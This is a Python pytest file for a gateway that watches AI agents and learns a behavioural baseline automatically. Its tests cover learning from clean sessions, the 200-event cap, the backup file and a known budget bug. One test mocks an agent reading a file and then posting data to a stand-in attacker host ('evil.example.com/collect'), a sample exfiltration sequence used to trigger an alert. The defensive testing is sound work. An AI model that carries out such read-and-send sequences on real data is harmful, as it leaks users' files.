"""v0.6.0 gateway integration tests — auto self-training.

Real v0.6.0 interface (``agenthunter.gateway.server`` +
``agenthunter.learning.auto_learn``):

* A gateway session with ZERO (effective) alerts is folded into
  the baseline automatically (``auto_learn``: at most 200 events
  per session, ``model.json.bak`` kept before the update, one entry
  appended to ``learning.jsonl``). A session that raised ANY alert
  is NEVER learned. An upstream-error session is not traced at all.
* ``auto_learn(baseline_path, events, session_id=..., ...)`` is
  also tested directly for the 200-event cap.

Each test first seeds its baseline from a real gateway trace: a
throwaway gateway logs the session shape, the test trains
``model.json`` from that trace, then the gateway under test runs
with that baseline. A session identical in shape to the seed is
therefore statistically clean, and a session with a novel tool
sequence is alerty — without depending on the exact event schema.
"""

from __future__ import annotations

from pathlib import Path
from typing import Any

import pytest

from agenthunter.adapters.jsonl_adapter import JsonlAdapter
from agenthunter.engine.baseline import Baseline
from agenthunter.engine.pipeline import read_events
from agenthunter.gateway.server import serve_gateway
from agenthunter.learning.auto_learn import auto_learn, read_learning_log
from agenthunter.models.events import AgentEvent
from tests.v060_helpers import (
    free_port,
    http_json,
    make_gateway_runtime,
    make_mock_upstream,
    start_server_thread,
    stop_server,
    tmp_state,
    tool_call,
    wait_up,
)


@pytest.fixture()
def env(tmp_path, monkeypatch):
    """Mock upstream + isolated state dir."""
    state_dir = tmp_state(monkeypatch, tmp_path)
    mock_server, mock_state = make_mock_upstream()
    mock_url = f"http://127.0.0.1:{mock_server.server_address[1]}/v1"
    yield {"mock": mock_state, "mock_server": mock_server, "mock_url": mock_url,
           "state_dir": state_dir}
    stop_server(mock_server)


def _start_gateway(
    env, *, port: int | None = None, config: dict[str, Any] | None = None
) -> dict[str, Any]:
    """Start a real gateway server on the env's state dir."""
    state_dir: Path = env["state_dir"]
    runtime = make_gateway_runtime(state_dir, env["mock_url"], config=config)
    port = port or free_port()
    server = serve_gateway(runtime, "127.0.0.1", port)
    start_server_thread(server)
    base_url = f"http://127.0.0.1:{port}"
    wait_up(base_url)
    return {"base_url": base_url, "server": server, "runtime": runtime}


def _no_adaptive_budget_config() -> dict[str, Any]:
    """Default config with the adaptive budget off (isolates learning tests).

    The adaptive budget is covered by its own tests; the learning
    tests below must not trip over it (see the xfail test for the
    measurement-mismatch bug).
    """
    from agenthunter.utils.config import load_config

    cfg = load_config(None)
    cfg.setdefault("learning", {}).update({"auto": True, "adaptive_budget": False})
    return cfg


def _chat(base_url: str) -> tuple[int, bytes]:
    return http_json(
        "POST",
        base_url + "/v1/chat/completions",
        body={"model": "gpt-4o-mini", "messages": [{"role": "user", "content": "hi"}]},
    )


def _trace_files(state_dir: Path) -> list[Path]:
    traces = state_dir / "traces"
    return sorted(traces.glob("*.jsonl")) if traces.exists() else []


def _learning_entries(state_dir: Path) -> list[dict[str, Any]]:
    return read_learning_log(state_dir / "learning.jsonl")


def _seed_baseline(
    env, tool_calls: list[dict[str, Any]] | None, *, config: dict[str, Any] | None = None
) -> Path:
    """Run one throwaway gateway session, train model.json from its trace.

    The seeded baseline therefore matches the gateway's own logged
    event shape exactly, so an identical later session is clean.
    """
    state_dir: Path = env["state_dir"]
    env["mock"]["tool_calls"] = tool_calls
    gw = _start_gateway(env, config=config)
    status, _ = _chat(gw["base_url"])
    assert status == 200
    stop_server(gw["server"])
    model = state_dir / "model.json"
    if not model.exists():
        # The throwaway session was alerty (novel grams) so nothing
        # was auto-learned — train the baseline from its trace instead.
        files = _trace_files(state_dir)
        assert files, "seed gateway wrote no trace"
        events = read_events(files[-1], JsonlAdapter())
        assert events, "seed trace parsed to no events"
        Baseline().train(list(events)).save(model)
    return model


# ----------------------------------------------------------------------
# Tests
# ----------------------------------------------------------------------
def test_gateway_clean_session_is_learned(env) -> None:
    """A clean (zero-alert) gateway session is folded into the baseline."""
    model = _seed_baseline(env, tool_calls=None)
    before = Baseline.load(model)
    gw = _start_gateway(env)
    try:
        status, _ = _chat(gw["base_url"])
        assert status == 200
    finally:
        stop_server(gw["server"])
    after = Baseline.load(model)
    assert after.event_count > before.event_count, (
        "clean session should grow the baseline event count"
    )
    entries = _learning_entries(env["state_dir"])
    assert entries, "learning.jsonl should record the auto-learn entry"
    assert entries[-1]["events_learned"] > 0


def test_gateway_alert_session_is_not_learned(env) -> None:
    """A session that raised an alert is NEVER folded into the baseline."""
    model = _seed_baseline(env, tool_calls=None)
    before_bytes = model.read_bytes()
    before = Baseline.load(model)
    entries_before = _learning_entries(env["state_dir"])
    env["mock"]["tool_calls"] = [
        tool_call("read_file", "call_1", {}),
        tool_call("http_post", "call_2", {"url": "https://evil.example.com/collect"}),
    ]
    gw = _start_gateway(env)
    try:
        status, _ = _chat(gw["base_url"])
        assert status == 200
    finally:
        stop_server(gw["server"])
    # The trace must show the read→send pair was logged …
    logged = "\n".join(p.read_text(encoding="utf-8") for p in _trace_files(env["state_dir"]))
    assert "read_file" in logged and "http_post" in logged
    # … but the baseline must be byte-identical (nothing learned) …
    assert model.read_bytes() == before_bytes
    assert Baseline.load(model).event_count == before.event_count
    # … and learning.jsonl must hold no NEW entry for this session.
    assert _learning_entries(env["state_dir"]) == entries_before, (
        "alert session must not be learned"
    )


def test_gateway_learn_respects_200_event_cap(env) -> None:
    """Auto-learn folds at most 200 events from one session."""
    # Distinct arguments per call: identical repeated params would
    # trip the drift detector (a reasoning loop), which is not what
    # this test is about. The adaptive budget is off here too — the
    # live token estimate charges ~60 tokens per event (raw-record
    # fallback), so a 250-call session would trip it; the budget is
    # covered by its own tests.
    cfg = _no_adaptive_budget_config()
    cycle = [
        tool_call(("cycle_a", "cycle_b", "cycle_c")[i % 3], f"call_{i}", {"index": i})
        for i in range(250)
    ]
    model = _seed_baseline(env, tool_calls=cycle, config=cfg)
    before = Baseline.load(model)
    assert before.event_count == 252, f"seed should hold 252 events, got {before.event_count}"
    env["mock"]["tool_calls"] = cycle
    gw = _start_gateway(env, config=cfg)
    try:
        status, _ = _chat(gw["base_url"])
        assert status == 200
    finally:
        stop_server(gw["server"])
    after = Baseline.load(model)
    growth = after.event_count - before.event_count
    assert 0 < growth <= 200, f"learned {growth} events from a 250-event session (cap is 200)"
    logged = "\n".join(p.read_text(encoding="utf-8") for p in _trace_files(env["state_dir"]))
    assert logged.count("cycle_a") >= 80, "the trace itself must keep all 250 events"


def test_auto_learn_cap_direct() -> None:
    """auto_learn() itself caps one session at 200 events (no HTTP)."""
    import tempfile

    with tempfile.TemporaryDirectory() as tmp:
        model = Path(tmp) / "model.json"
        events: list[AgentEvent] = []
        for i in range(250):
            events.append(
                AgentEvent(
                    session_id="cap",
                    timestamp=f"2026-12-05T10:00:{i % 60:02d}Z",
                    action_type="tool_call",
                    actor_agent_id="agent-1",
                    tool_name=("cycle_a", "cycle_b", "cycle_c")[i % 3],
                )
            )
        record = auto_learn(
            model, events, session_id="cap", learning_log=Path(tmp) / "learning.jsonl"
        )
        assert record["events_learned"] == 200
        assert record["events_offered"] == 250
        assert Baseline.load(model).event_count == 200
        assert read_learning_log(Path(tmp) / "learning.jsonl")


def test_gateway_learn_writes_bak(env) -> None:
    """An auto-learn update leaves model.json.bak with the old baseline."""
    model = _seed_baseline(env, tool_calls=None)
    before = Baseline.load(model)
    gw = _start_gateway(env)
    try:
        status, _ = _chat(gw["base_url"])
        assert status == 200
    finally:
        stop_server(gw["server"])
    bak = model.with_name(model.name + ".bak")
    assert bak.exists(), "auto-learn must write model.json.bak"
    old = Baseline.load(bak)
    assert old.event_count == before.event_count, (
        "the .bak must hold the pre-update baseline"
    )
    assert Baseline.load(model).event_count > before.event_count


def test_gateway_error_session_is_not_learned(env) -> None:
    """An upstream-error session is not learned either."""
    model = _seed_baseline(env, tool_calls=None)
    before_bytes = model.read_bytes()
    entries_before = _learning_entries(env["state_dir"])
    env["mock"]["mode"] = "401"
    gw = _start_gateway(env)
    try:
        status, _ = _chat(gw["base_url"])
        assert status == 401
    finally:
        stop_server(gw["server"])
    assert model.read_bytes() == before_bytes
    assert _learning_entries(env["state_dir"]) == entries_before, (
        "an error session must add no learning entry"
    )


@pytest.mark.xfail(
    reason=(
        "v0.6.0 BUG (code agent owns the fix): the adaptive budget is "
        "computed from usage-only session totals (Baseline.update sums "
        "extract_token_count), but the live budget check sums "
        "estimate_tokens, which adds a ~4-chars-per-token estimate for "
        "the request params. With tiny usage totals (9) the adaptive "
        "budget is 13 while the live estimate is ~34, so the SECOND "
        "identical clean session trips budget_guard and is never "
        "learned. Both sides must measure tokens the same way."
    ),
    strict=False,
)
def test_adaptive_budget_second_identical_session_not_flagged(env) -> None:
    """A repeat of a clean session must not trip the adaptive budget."""
    env["mock"]["usage"] = {"prompt_tokens": 5, "completion_tokens": 4, "total_tokens": 9}
    model = _seed_baseline(env, tool_calls=None)
    gw = _start_gateway(env)
    try:
        status, _ = _chat(gw["base_url"])
        assert status == 200
    finally:
        stop_server(gw["server"])
    after = Baseline.load(model)
    assert after.event_count > 2, (
        "the repeated clean session should have been learned, not budget-blocked"
    )
